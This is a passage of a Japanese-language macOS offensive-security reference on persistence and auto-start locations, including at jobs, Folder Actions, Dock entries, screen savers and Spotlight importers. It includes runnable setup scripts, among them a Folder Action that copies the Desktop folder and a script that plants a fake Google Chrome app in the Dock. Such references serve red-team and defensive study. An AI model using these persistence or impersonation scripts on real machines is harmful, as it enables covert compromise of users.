`~/Library/Application Support/com.apple.backgroundtaskmanagementagent`は実装の詳細であり、ファイルを書き込むだけでペイロードをインストールできる、サポート対象の場所ではありません。古い`SMLoginItemSetEnabled` APIは、新しいヘルパーでは`SMAppService`に置き換えられています。このページで以前示されていた`/var/db/com.apple.xpc.launchd/loginitems.501.plist`のパスは、macOS 26.5.2のテスト機には存在しませんでした。最新のログイン項目を評価する際は、推定したデータベースのパスではなく、登録APIとシステムUIの状態を確認してください。

### <span class="translation-source-anchor" id="zip-as-login-item"></span>ログイン項目としてのZIP

（前の「ログイン項目」のセクションを参照。これはその補足です）

**ZIP**ファイルを**ログイン項目**として保存すると、**`Archive Utility`** が開きます。たとえば、そのZIPファイルが **`~/Library`** に保存されていて、バックドアを含むフォルダ **`LaunchAgents/file.plist`** が入っていた場合、そのフォルダが作成され（デフォルトでは存在しません）、plistが追加されます。そのため、次回ユーザーがログインすると、plistに記載された**バックドアが実行されます**。

別の方法として、ユーザーのHOME内に **`.bash_profile`** と **`.zshenv`** ファイルを作成する方法があります。これならLaunchAgentsフォルダがすでに存在していても、この手法は機能します。

### <span class="translation-source-anchor" id="at"></span>対象

解説記事：[https://theevilbit.github.io/beyond/beyond_0014/](https://theevilbit.github.io/beyond/beyond_0014/)<sup>[[16]](#references)</sup>

- サンドボックスの回避に有用：[✅](https://emojipedia.org/check-mark-button)
  - **`at`** を**実行**する必要があり、かつ**有効**になっている必要があります
- TCCの回避：[🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-13"></span>場所

- **`at`** を**実行**する必要があり、かつ**有効**になっている必要があります

#### <span class="translation-source-anchor" id="description-4"></span>**説明**

`at`タスクは、指定した時刻に実行する**単発タスクのスケジュール**用に設計されています。cronジョブとは異なり、`at`タスクは実行後に自動的に削除されます。これらのタスクはシステムの再起動後も保持されるため、状況によってはセキュリティ上の懸念となる点に注意が必要です。<sup>[[16]](#references)</sup>

同梱されている`com.apple.atrun.plist`では`Disabled = true`になっていますが、launchdは有効／無効の実効的なオーバーライドを別途保持しています。macOS 26.5.2のテストマシンでは、`launchctl print-disabled system`の結果、同梱キーの設定にかかわらず、`com.apple.atrun`は**有効**と報告されました。`at`ジョブが実行されると主張する前に、実効状態を確認してください。

```bash
launchctl print-disabled system | grep 'com.apple.atrun'
launchctl print system/com.apple.atrun
```

管理者は`launchctl`を使って無効化された`atrun`サービスを有効にできます。以下はシステムサービスの状態を変更する過去の例であり、調査用Macでは**実行していません**。

```bash
sudo launchctl load -F /System/Library/LaunchDaemons/com.apple.atrun.plist
```

これにより、1時間後にファイルが作成されます。

```bash
echo "echo 11 > /tmp/at.txt" | at now+1
```

`atq:`を使ってジョブキューを確認します。

```shell-session
sh-3.2# atq
26	Tue Apr 27 00:46:00 2021
22	Wed Apr 28 00:29:00 2021
```

上の例では、スケジュールされたジョブが2つ確認できます。`at -c JOBNUMBER`を使うと、ジョブの詳細を表示できます。

```shell-session
sh-3.2# at -c 26
#!/bin/sh
# atrun uid=0 gid=0
# mail csaby 0
umask 22
SHELL=/bin/sh; export SHELL
TERM=xterm-256color; export TERM
USER=root; export USER
SUDO_USER=csaby; export SUDO_USER
SUDO_UID=501; export SUDO_UID
SSH_AUTH_SOCK=/private/tmp/com.apple.launchd.co51iLHIjf/Listeners; export SSH_AUTH_SOCK
__CF_USER_TEXT_ENCODING=0x0:0:0; export __CF_USER_TEXT_ENCODING
MAIL=/var/mail/root; export MAIL
PATH=/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin; export PATH
PWD=/Users/csaby; export PWD
SHLVL=1; export SHLVL
SUDO_COMMAND=/usr/bin/su; export SUDO_COMMAND
HOME=/var/root; export HOME
LOGNAME=root; export LOGNAME
LC_CTYPE=UTF-8; export LC_CTYPE
SUDO_GID=20; export SUDO_GID
_=/usr/bin/at; export _
cd /Users/csaby || {
	 echo 'Execution directory inaccessible' >&2
	 exit 1
}
unset OLDPWD
echo 11 > /tmp/at.txt
```

> [!WARNING]
> ATタスクが有効になっていない場合、作成されたタスクは実行されません。

**ジョブファイル**は`/private/var/at/jobs/`にあります。

```
sh-3.2# ls -l /private/var/at/jobs/
total 32
-rw-r--r--  1 root  wheel    6 Apr 27 00:46 .SEQ
-rw-------  1 root  wheel    0 Apr 26 23:17 .lockfile
-r--------  1 root  wheel  803 Apr 27 00:46 a00019019bdcd2
-rwx------  1 root  wheel  803 Apr 27 00:46 a0001a019bdcd2
```

ファイル名にはキュー、ジョブ番号、実行予定時刻が含まれています。例として`a0001a019bdcd2`を見てみましょう。

- `a` - これはキューです
- `0001a` - 16進数のジョブ番号、`0x1a = 26`
- `019bdcd2` - 16進数の時刻。エポックから経過した分数を表します。`0x019bdcd2`は10進数で`26991826`です。これに60を掛けると`1619509560`となり、これは`GMT: 2021. April 27., Tuesday 7:46:00`です。

ジョブファイルを出力すると、`at -c`を使って得たものと同じ情報が含まれていることがわかります。

### <span class="translation-source-anchor" id="calendar-open-file-alerts"></span>カレンダーのファイルを開くアラート

- **書き込み先：** カレンダーイベントのカスタム**ファイルを開く**アラートで**すでに選択されている**実行可能なアプリバンドルまたはその他のファイル。アラート自体の作成や編集には、カレンダーまたは承認済みのカレンダーデータソースを通じて、そのカレンダーイベントにアクセスする必要があります。無関係なファイルへの書き込みではアラートは作成されません。
- **トリガー：** カレンダーがイベントを処理するMacでの、アラートの予定時刻。繰り返しイベントでは、この動作も繰り返されます。[Appleの最新のカレンダーガイド](https://support.apple.com/guide/calendar/icl1012/mac)では、macOS 26の**カスタム → ファイルを開く**アラートオプションが確認されています。
- **実行時のユーザーと制限：** カレンダーは、サインイン中のユーザーとして、選択されたファイルを関連付けられたアプリケーションで開きます。アプリバンドルを起動すると、そのコードが当該ユーザーとして実行されることがありますが、Gatekeeper、隔離属性、その他のmacOSのチェックが適用されます。単なるスクリプトファイルはエディタで開くだけの場合があります。拡張子だけではコードが実行されることの証明にはなりません。

候補を安全に評価するには、カレンダーでイベントのアラートと、選択されたファイルのアクセス権を確認してください。この手順はAppleのガイドに基づいて記載したもので、稼働中のカレンダーを変更し、デスクトップイベントを待つことになるため、調査用Macでは**実行していません**。使い捨てアカウントで、マーカーを記録するだけのアプリバンドルを選択し、近い将来の「ファイルを開く」アラートを設定して起動を確認した後、イベントとアプリを削除することでテストできます。

### <span class="translation-source-anchor" id="shortcuts-automations-on-macos"></span>macOSのショートカットオートメーション

- **書き込み先：** ショートカットのアクションから**すでに参照されている**実行可能ファイル、または権限を持つユーザーが編集できる既存のショートカット。無関係な`.shortcut`ファイルや、文書化されていないショートカットデータベースへの書き込みは、サポート対象のオートメーション登録方法ではありません。
- **トリガーと実行ユーザー：** 時刻やアプリのイベントなど、事前に設定され有効になっているオートメーションイベントが、サインイン中のユーザーのショートカットを起動します。[Appleの最新のMacオートメーションガイド](https://support.apple.com/guide/shortcuts-mac/add-automations-apdfbdbd7123/mac)では、対応するイベント、確認なしでオートメーションを実行できる条件、トリガーの削除方法が説明されています。[Appleのショートカットのプライバシーガイド](https://support.apple.com/guide/shortcuts-mac/apdfeb05586f/mac)では、スクリプトアクションに**スクリプトの実行を許可**する必要があると定めています。また、個々のアクションがアクセス許可を求める場合もあります。

これは、**既存のアクションが書き込み可能な対象を読み込む場合に限り**、条件付きで書き込みから実行へとつながる経路です。UIから新しいオートメーションを作成すると稼働中の設定が変更されるため、調査用Macでは試していません。使い捨てアカウントでは、所有者が、スクリプトで`/tmp/ht-shortcuts-marker`に書き込みを行う時刻指定のショートカットを設定し、必要なアクセス許可を有効にできます。イベント後にマーカーを確認し、その後オートメーション、ショートカット、マーカーを削除します。

### <span class="translation-source-anchor" id="automator-actions-and-quick-actions"></span>Automatorのアクションとクイックアクション

- **書き込み先：** アクションバンドルの場合、ユーザー用は`~/Library/Automator/*.action`、管理者用は`/Library/Automator/*.action`です。保存したクイックアクションのワークフローは、通常`~/Library/Services/*.workflow`に保存されます。ユーザーが選択した実際のワークフローのパスを確認してください。[AppleのAutomatorフレームワークリファレンス](https://developer.apple.com/documentation/automator)には、アクションの検索ディレクトリが記載されています。
- **トリガー：** Automatorは実行時に利用可能なアクションバンドルを読み込みますが、アクションのタスクが実行されるのは、それを使用するワークフローが実行されたときです。クイックアクションは、ユーザーがFinder、サービス、またはほかの表示されたメニューから選択すると実行されます。フォルダアクションのワークフローは、アイテムが**すでに設定されている**フォルダに追加されると実行され、カレンダーアラームのワークフローはイベントの時刻に実行されます。こうしたイベントの違いについては[Appleのワークフローの種類](https://support.apple.com/guide/automator/aut7cac58839/mac)で説明されています。アクションやワークフローを書いただけでは、フォルダの設定やカレンダーイベントのスケジュールは行われません。
- **実行主体と実行条件：** ワークフローを実行するアカウント。Automatorまたは呼び出し元のアプリがアクションを読み込む必要があり、現在のコード署名やプライバシーに関するチェックで許可される必要があります。アクティブなワークフローがすでに参照している書き込み可能なアクションバンドルは、新しいアクションをインストールして選択されるのを待つ場合とは異なります。

macOS 26.5.2のテスト用Macには、ユーザーの`Automator`ディレクトリと`Services`ディレクトリがありましたが、`/Library/Automator`はありませんでした。実際に動作するワークフローの作成、設定、実行は行っていません。特定の読み込み経路を確認するには、使い捨てのアカウントと、マーカーのみを記録するアクション／ワークフローを使用してください。このイベントの発生元について詳しくは、別項の[フォルダアクション](#folder-actions)をご覧ください。

### <span class="translation-source-anchor" id="folder-actions"></span>フォルダアクション

解説：[https://theevilbit.github.io/beyond/beyond_0024/](https://theevilbit.github.io/beyond/beyond_0024/)<sup>[[17]](#references)</sup>\
解説：[https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)<sup>[[18]](#references)</sup>

- サンドボックスの回避に有用：[✅](https://emojipedia.org/check-mark-button)
  - フォルダアクションを設定するには、引数を指定して`osascript`を呼び出し、**`System Events`** にアクセスできる必要があります。
- TCCの回避：[🟠](https://emojipedia.org/large-orange-circle)
  - デスクトップ、書類、ダウンロードなど、一部の基本的なTCC権限があります。

#### <span class="translation-source-anchor" id="location-14"></span>場所

- **`/Library/Scripts/Folder Action Scripts`**
  - ルート権限が必要
  - **トリガー**：指定したフォルダへのアクセス
- **`~/Library/Scripts/Folder Action Scripts`**
  - **トリガー**：指定したフォルダへのアクセス

#### <span class="translation-source-anchor" id="description--exploitation-10"></span>説明と悪用方法

フォルダアクションは、アイテムの追加や削除、フォルダウインドウを開く、サイズを変更するといった操作など、フォルダの変更によって自動的に起動するスクリプトです。これらのアクションはさまざまなタスクに利用でき、FinderのUIやターミナルコマンドなど、複数の方法で起動できます。<sup>[[17]](#references)[[18]](#references)</sup>

フォルダアクションを設定する方法には、次のようなものがあります：

1. [Automator](https://support.apple.com/guide/automator/welcome/mac)でフォルダアクションのワークフローを作成し、サービスとしてインストールする。
2. フォルダのコンテキストメニューにある「フォルダアクション設定」から、スクリプトを手動で関連付ける。
3. OSAScriptを使って`System Events.app`にAppleイベントメッセージを送り、フォルダアクションをプログラムで設定する。
   - この方法は、アクションをシステムに組み込んで永続性を確保するのに特に役立ちます。

以下のスクリプトは、フォルダアクションで実行できるスクリプトの例です。

```applescript
// source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

上記のスクリプトをフォルダアクションで使えるようにするには、次のコマンドでコンパイルします。

```bash
osacompile -l JavaScript -o folder.scpt source.js
```

スクリプトをコンパイルしたら、以下のスクリプトを実行してフォルダアクションを設定します。このスクリプトは、フォルダアクションをグローバルに有効化し、先ほどコンパイルしたスクリプトをデスクトップフォルダに関連付けます。

```javascript
// Enabling and attaching Folder Action
var se = Application("System Events")
se.folderActionsEnabled = true
var myScript = se.Script({ name: "source.js", posixPath: "/tmp/source.js" })
var fa = se.FolderAction({ name: "Desktop", path: "/Users/username/Desktop" })
se.folderActions.push(fa)
fa.scripts.push(myScript)
```

次のコマンドでセットアップスクリプトを実行します。

```bash
osascript -l JavaScript /Users/username/attach.scpt
```

- GUIを使ってこの永続化を実装する方法は次のとおりです。

実行するスクリプトは次のとおりです。

```applescript:source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

次のコマンドでコンパイルします。`osacompile -l JavaScript -o folder.scpt source.js`

次の場所に移動します。

```bash
mkdir -p "$HOME/Library/Scripts/Folder Action Scripts"
mv /tmp/folder.scpt "$HOME/Library/Scripts/Folder Action Scripts"
```

次に、`Folder Actions Setup`アプリを開き、**監視するフォルダ**を選択して、該当するスクリプトとして **`folder.scpt`** を選択します（私の場合はoutput2.scpという名前にしました）。

<figure><img src="../images/image (39).png" alt="" width="297"><figcaption></figcaption></figure>

そのフォルダを**Finder**で開くと、スクリプトが実行されます。

この設定は、**`~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** にある**plist**にbase64形式で保存されました。

次に、GUIにアクセスせずにこの永続化を設定してみましょう。

1. **`~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`を`/tmp`にコピー**してバックアップします。
   - `cp ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist /tmp`
2. 設定したフォルダアクションを**削除**します。

<figure><img src="../images/image (40).png" alt=""><figcaption></figcaption></figure>

これで環境が空になりました。

3. バックアップファイルをコピーします。`cp /tmp/com.apple.FolderActionsDispatcher.plist ~/Library/Preferences/`
4. Folder Actions Setup.appを開いて、この設定を読み込みます。`open "/System/Library/CoreServices/Applications/Folder Actions Setup.app/"`

> [!CAUTION]
> これは私の環境ではうまくいきませんでしたが、以下は記事に記載されていた手順です。(

### <span class="translation-source-anchor" id="dock-shortcuts"></span>Dockのショートカット

記事：[https://theevilbit.github.io/beyond/beyond_0027/](https://theevilbit.github.io/beyond/beyond_0027/)<sup>[[19]](#references)</sup>

- サンドボックスの回避に有用: [✅](https://emojipedia.org/check-mark-button)
  - ただし、システム内に悪意のあるアプリケーションをインストールしておく必要があります
- TCCの回避: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-15"></span>場所

- `~/Library/Preferences/com.apple.dock.plist`
  - **トリガー**: ユーザーがDock内のアプリをクリックしたとき

#### <span class="translation-source-anchor" id="description--exploitation-11"></span>説明と悪用方法

Dockに表示されるすべてのアプリケーションは、次のplistで指定されています: **`~/Library/Preferences/com.apple.dock.plist`**<sup>[[19]](#references)</sup>

次の方法だけで**アプリケーションを追加**できます:

```bash
# Add /System/Applications/Books.app
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/System/Applications/Books.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'

# Restart Dock
killall Dock
```

**ソーシャルエンジニアリング**を利用すれば、Dock内で**たとえばGoogle Chromeになりすまし**、実際には独自のスクリプトを実行できます:

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
echo '#!/bin/sh
open /Applications/Google\ Chrome.app/ &
touch /tmp/ImGoogleChrome' > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << EOF > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
killall Dock
```

### <span class="translation-source-anchor" id="input-methods"></span>入力メソッド

- **書き込み対象:** ユーザーの場合は`~/Library/Input Methods/`、管理者の場合は`/Library/Input Methods/`にインストールされた、コードを含む入力メソッドアプリのバンドル。これはAppleのプレーンテキスト形式の`.inputplugin`キーボードマッピングファイルとは異なります。後者だけでは任意のコードを実行するペイロードにはなりません。
- **トリガー:** ユーザーが**システム設定 → キーボード → テキスト入力**で入力ソースを追加または有効にし、その後それを選択するか使用します。ディレクトリにコピーしただけのバンドルは、macOSがそれを起動する証拠にはなりません。[Appleの最新の入力ソースガイド](https://support.apple.com/guide/mac-help/mchl84525d76/mac)では、入力ソースの有効化と切り替えについて説明されています。[AppleのInputMethodKitドキュメント](https://developer.apple.com/documentation/inputmethodkit)では、コードを含む入力メソッドについて説明されています。
- **実行時のユーザーと制約:** このメソッドはサインイン中のユーザーとして実行され、入力メソッドの登録、コード署名、現在のmacOSセキュリティチェックの対象となります。実行ファイルを書き換え可能な既存の有効なメソッドについては、別途その経路と署名を確認する必要があります。

Appleの[以前の他社製入力メソッドに関する注記](https://developer.apple.com/library/archive/qa/qa1810/_index.html)では、特定のパレットメソッドをこれらのディレクトリにコピーしても、「入力ソース」に表示されるとは限らないとすでに警告していました。macOS 26.5.2を使った調査用Macではユーザーディレクトリが存在しますが、バンドルはインストールも有効化もされていません。そのため、これはローカルで実行した結果ではなく、条件付きの経路として記録されています。

### <span class="translation-source-anchor" id="color-pickers"></span>カラーピッカー

解説: [https://theevilbit.github.io/beyond/beyond_0017](https://theevilbit.github.io/beyond/beyond_0017/)<sup>[[20]](#references)</sup>

- サンドボックスの回避に有用: [🟠](https://emojipedia.org/large-orange-circle)
  - 非常に限定的な操作を行う必要があります
  - 最終的には別のサンドボックスに入ることになります
- TCCの回避: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-16"></span>場所

- `/Library/ColorPickers`
  - root権限が必要
  - トリガー：カラーピッカーを使用する
- `~/Library/ColorPickers`
  - トリガー：カラーピッカーを使用する

#### <span class="translation-source-anchor" id="description--exploit"></span>説明と悪用方法

**カラーピッカーの**バンドルをコードとともにコンパイルし（例として[**こちら**](https://github.com/viktorstrate/color-picker-plus)を使用できます）、コンストラクターを追加します（[スクリーンセーバーのセクション](macos-auto-start-locations.md#screen-saver)のように）。さらに、バンドルを`~/Library/ColorPickers`にコピーします。<sup>[[20]](#references)</sup>

その後、カラーピッカーが呼び出されると、バンドルも実行されます。

これは、互換性のあるアプリがシステムのカラーパネルを開き、インストール済みのピッカーを選択することを前提としています。[Appleのカラーパネルのガイド](https://developer.apple.com/library/archive/documentation/Cocoa/Conceptual/DrawColor/Tasks/AddingColorPickers.html)では、従来のバンドル配置場所について説明しています。ローカルパスの確認では従来のカラーピッカーXPCサービスが見つかりましたが、調査対象のMacにはピッカーがインストールも読み込みもされていませんでした。パスだけからTCCの回避が可能だと推測しないでください。

ライブラリを読み込むバイナリには**非常に厳しいサンドボックス**が適用されていることに注意してください：`/System/Library/Frameworks/AppKit.framework/Versions/C/XPCServices/LegacyExternalColorPickerService-x86_64.xpc/Contents/MacOS/LegacyExternalColorPickerService-x86_64`

```bash
[Key] com.apple.security.temporary-exception.sbpl
	[Value]
		[Array]
			[String] (deny file-write* (home-subpath "/Library/Colors"))
			[String] (allow file-read* process-exec file-map-executable (home-subpath "/Library/ColorPickers"))
			[String] (allow file-read* (extension "com.apple.app-sandbox.read"))
```

### <span class="translation-source-anchor" id="finder-sync-plugins"></span>Finder Syncプラグイン

**解説**：[https://theevilbit.github.io/beyond/beyond_0026/](https://theevilbit.github.io/beyond/beyond_0026/)<sup>[[21]](#references)</sup>\
**解説**：[https://objective-see.org/blog/blog_0x11.html](https://objective-see.org/blog/blog_0x11.html)<sup>[[22]](#references)</sup>

- サンドボックスの回避に有用：**いいえ。独自のアプリを実行する必要があるため**
- TCCの回避：有効化された拡張機能のサンドボックスと権限によります。一般的な回避方法は確認されていません。

#### <span class="translation-source-anchor" id="location-17"></span>場所

- 特定のアプリ

#### <span class="translation-source-anchor" id="description--exploit-1"></span>説明と悪用方法

Finder Sync拡張機能を備えたアプリケーションの例は[**こちらにあります**](https://github.com/D00MFist/InSync)。

アプリケーションには`Finder Sync Extensions`を含めることができます。この拡張機能は、実行されるアプリケーション内に配置されます。さらに、拡張機能がコードを実行するには、有効なApple開発者証明書で**署名されている必要があり**、**サンドボックス化**され（制限を緩和する例外を追加できる場合もあります）、次のような方法で登録する必要があります：<sup>[[21]](#references)[[22]](#references)</sup>

インストールされた拡張機能は、**有効化**され、関連するFinderの場所または項目に対して呼び出される必要もあります。任意の`.appex`バンドルを書き込むだけでは不十分です。[AppleのFinder Sync API](https://developer.apple.com/documentation/findersync/fifindersynccontroller/isextensionenabled)では、有効化状態を確認できます。以下の`pluginkit`コマンドは、明示的な登録と有効化の例であり、ファイルを置くだけで自動起動する方法ではありません。この方法はドキュメントの確認のみ行っており、調査用Macに新しい拡張機能をインストールしたり、有効にしたりしていません。

```bash
pluginkit -a /Applications/FindIt.app/Contents/PlugIns/FindItSync.appex
pluginkit -e use -i com.example.InSync.InSync
```

### <span class="translation-source-anchor" id="screen-saver"></span>スクリーンセーバー

解説: [https://theevilbit.github.io/beyond/beyond_0016/](https://theevilbit.github.io/beyond/beyond_0016/)<sup>[[23]](#references)</sup>\
解説: [https://posts.specterops.io/saving-your-access-d562bf5bf90b](https://posts.specterops.io/saving-your-access-d562bf5bf90b)<sup>[[24]](#references)</sup>

- サンドボックスの回避に有用: [🟠](https://emojipedia.org/large-orange-circle)
  - ただし、最終的には一般的なアプリケーションのサンドボックス内に入ります
- TCCの回避: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-18"></span>場所

- `/System/Library/Screen Savers`
  - root権限が必要
  - **トリガー**: スクリーンセーバーを選択
- `/Library/Screen Savers`
  - root権限が必要
  - **トリガー**: スクリーンセーバーを選択
- `~/Library/Screen Savers`
  - **トリガー**: スクリーンセーバーを選択

<figure><img src="../images/image (38).png" alt="" width="375"><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="description--exploit-2"></span>説明とエクスプロイト

Xcodeで新しいプロジェクトを作成し、新しい**スクリーンセーバー**を生成するテンプレートを選択します。次に、そこにコードを記述します。たとえば、次のコードを使ってログを生成できます。<sup>[[23]](#references)[[24]](#references)</sup>

**ビルド**し、`.saver`バンドルを **`~/Library/Screen Savers`** にコピーします。次に、スクリーンセーバーのGUIを開いてそれをクリックするだけで、多数のログが生成されるはずです:

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "hello_screensaver"'

Timestamp                       (process)[PID]
2023-09-27 22:55:39.622369+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver void custom(int, const char **)
2023-09-27 22:55:39.622623+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView initWithFrame:isPreview:]
2023-09-27 22:55:39.622704+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView hasConfigureSheet]
```

> [!CAUTION]
> このコードを読み込むバイナリのエンタイトルメント（`/System/Library/Frameworks/ScreenSaver.framework/PlugIns/legacyScreenSaver.appex/Contents/MacOS/legacyScreenSaver`）に **`com.apple.security.app-sandbox`** が含まれているため、**一般的なアプリケーションのサンドボックス内に入る**ことに注意してください。

スクリーンセーバーのコード:

```objectivec
//
//  ScreenSaverExampleView.m
//  ScreenSaverExample
//
//  Created by Carlos Polop on 27/9/23.
//

#import "ScreenSaverExampleView.h"

@implementation ScreenSaverExampleView

- (instancetype)initWithFrame:(NSRect)frame isPreview:(BOOL)isPreview
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    self = [super initWithFrame:frame isPreview:isPreview];
    if (self) {
        [self setAnimationTimeInterval:1/30.0];
    }
    return self;
}

- (void)startAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super startAnimation];
}

- (void)stopAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super stopAnimation];
}

- (void)drawRect:(NSRect)rect
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super drawRect:rect];
}

- (void)animateOneFrame
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return;
}

- (BOOL)hasConfigureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return NO;
}

- (NSWindow*)configureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return nil;
}

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
}

@end
```

### <span class="translation-source-anchor" id="spotlight-plugins"></span>Spotlightプラグイン

解説: [https://theevilbit.github.io/beyond/beyond_0011/](https://theevilbit.github.io/beyond/beyond_0011/)<sup>[[25]](#references)</sup>

- サンドボックスの回避に有用: [🟠](https://emojipedia.org/large-orange-circle)
  - ただし、最終的にはアプリケーションのサンドボックス内に入ります
- TCCの回避: [🔴](https://emojipedia.org/large-red-circle)
  - サンドボックスの制限は非常に厳しいようです

#### <span class="translation-source-anchor" id="location-19"></span>場所

- `~/Library/Spotlight/`
  - **トリガー**：spotlightプラグインが管理する拡張子の新しいファイルが作成される。
- `/Library/Spotlight/`
  - **トリガー**：spotlightプラグインが管理する拡張子の新しいファイルが作成される。
  - root権限が必要
- `/System/Library/Spotlight/`
  - **トリガー**：spotlightプラグインが管理する拡張子の新しいファイルが作成される。
  - root権限が必要
- `Some.app/Contents/Library/Spotlight/`
  - **トリガー**：spotlightプラグインが管理する拡張子の新しいファイルが作成される。
  - 新しいアプリが必要

#### <span class="translation-source-anchor" id="description--exploitation-12"></span>説明と悪用

SpotlightはmacOSに組み込まれた検索機能で、ユーザーがコンピュータ上のデータに**すばやく包括的にアクセスできる**よう設計されています。\
この高速検索機能を実現するため、Spotlightは**独自のデータベース**を保持し、**ほとんどのファイルを解析**してインデックスを作成することで、ファイル名と内容の両方をすばやく検索できるようにしています。<sup>[[25]](#references)</sup>

Spotlightの基盤となる仕組みには、**「メタデータサーバー」。** を意味する「mds」という名前の中央プロセスが関わっています。このプロセスがSpotlightサービス全体を統括します。これを補完するため、複数の「mdworker」デーモンが、さまざまなファイル形式のインデックス作成など、多様な保守タスクを実行します（`ps -ef | grep mdworker`）。これらのタスクは、Spotlightインポータープラグイン、つまり **「.mdimporterバンドル**」によって可能になります。これにより、Spotlightは多種多様なファイル形式のコンテンツを理解し、インデックス化できます。

プラグイン、すなわち **`.mdimporter`バンドル**は、前述の場所にあります。新しいバンドルが検出され、ファイルタイプに一致する必要があります。また、Spotlightが一致するファイルを実際にインデックス化しなければなりません。バンドルをコピーしただけでは、読み込まれた証拠にはなりません。[AppleのMDImporterリファレンス](https://developer.apple.com/documentation/coreservices/file_metadata/mdimporter)では、読み込みは対象となる変更済みファイルに関連付けられています。macOS 26でのSpotlightインポーターの実行は、ここではテストしていません。

実行中に読み込まれている`mdimporters`を**すべて見つける**ことができます：

```bash
mdimport -L
Paths: id(501) (
    "/System/Library/Spotlight/iWork.mdimporter",
    "/System/Library/Spotlight/iPhoto.mdimporter",
    "/System/Library/Spotlight/PDF.mdimporter",
    [...]
```

たとえば、**/Library/Spotlight/iBooksAuthor.mdimporter**は、次の種類のファイル（拡張子`.iba`、`.book`など）の解析に使用されます：

```json
plutil -p /Library/Spotlight/iBooksAuthor.mdimporter/Contents/Info.plist

[...]
"CFBundleDocumentTypes" => [
    0 => {
      "CFBundleTypeName" => "iBooks Author Book"
      "CFBundleTypeRole" => "MDImporter"
      "LSItemContentTypes" => [
        0 => "com.apple.ibooksauthor.book"
        1 => "com.apple.ibooksauthor.pkgbook"
        2 => "com.apple.ibooksauthor.template"
        3 => "com.apple.ibooksauthor.pkgtemplate"
      ]
      "LSTypeIsPackage" => 0
    }
  ]
[...]
 => {
      "UTTypeConformsTo" => [
        0 => "public.data"
        1 => "public.composite-content"
      ]
      "UTTypeDescription" => "iBooks Author Book"
      "UTTypeIdentifier" => "com.apple.ibooksauthor.book"
      "UTTypeReferenceURL" => "http://www.apple.com/ibooksauthor"
      "UTTypeTagSpecification" => {
        "public.filename-extension" => [
          0 => "iba"
          1 => "book"
        ]
      }
    }
[...]
```

> [!CAUTION]
> 他の`mdimporter`のPlistを確認しても、**`UTTypeConformsTo`** エントリが見つからない場合があります。これは組み込みの _Uniform Type Identifiers_（[UTI](https://en.wikipedia.org/wiki/Uniform_Type_Identifier)）であり、拡張子を指定する必要がないためです。
>
> さらに、システム標準のプラグインが常に優先されるため、攻撃者がアクセスできるのは、Apple独自の`mdimporters`ではインデックス化されないファイルに限られます。

